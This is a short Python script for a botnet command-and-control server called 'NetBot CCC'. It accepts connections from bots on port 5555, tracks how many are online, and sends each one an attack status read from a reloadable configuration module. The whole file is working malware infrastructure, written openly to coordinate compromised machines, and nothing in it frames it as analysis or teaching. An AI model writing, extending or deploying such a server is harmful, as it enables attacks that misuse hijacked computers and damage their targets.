#!/usr/bin/python


import socket
import threading
from importlib import reload
import sys

print("[+] NetBot Command and Control Server (CCC) v1.0 Running on Python 3.10+")


def config():
	import netbot_config
	netbot_config = reload(netbot_config)
	return netbot_config.ATTACK_STATUS


def threaded(c, lock):
	try:
		while True:
			data = c.recv(1024)
			if not data:
				with lock:
					global connected
					connected = connected - 1
					print('\x1b[0;30;41m' + ' Bot went Offline! ' + '\x1b[0m', 'Disconnected from CCC :', c.getpeername()[0], ':', c.getpeername()[1], '\x1b[6;30;43m' + ' Total Bots Connected:', connected, '\x1b[0m')
				break
			c.send(config().encode())
	except Exception as e:
		print(f'[ERROR] Connection error: {e}')
		with lock:
			connected = connected - 1
	finally:
		try:
			c.close()
		except:
			pass


def Main():
	host = "0.0.0.0"
	port = 5555
	global connected
	connected = 0
	lock = threading.Lock()

	s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
	s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
	
	try:
		s.bind((host, port))
		s.listen(50)
		print(f'[*] Server listening on {host}:{port}')
		
		while True:
			try:
				c, addr = s.accept()
				with lock:
					connected = connected + 1
					print('\x1b[0;30;42m' + ' Bot is now Online! ' + '\x1b[0m', 'Connected to CCC :', addr[0], ':', addr[1], '\x1b[6;30;43m' + ' Total Bots Connected:', connected, '\x1b[0m')

				threading.Thread(target=threaded, args=(c, lock), daemon=True).start()
			except KeyboardInterrupt:
				print('[*] Shutting down...')
				break
			except Exception as e:
				print(f'[ERROR] Accept error: {e}')
	except Exception as e:
		print(f'[ERROR] Server error: {e}')
	finally:
		s.close()
		print('[*] Server stopped')



if __name__ == '__main__':
	Main()
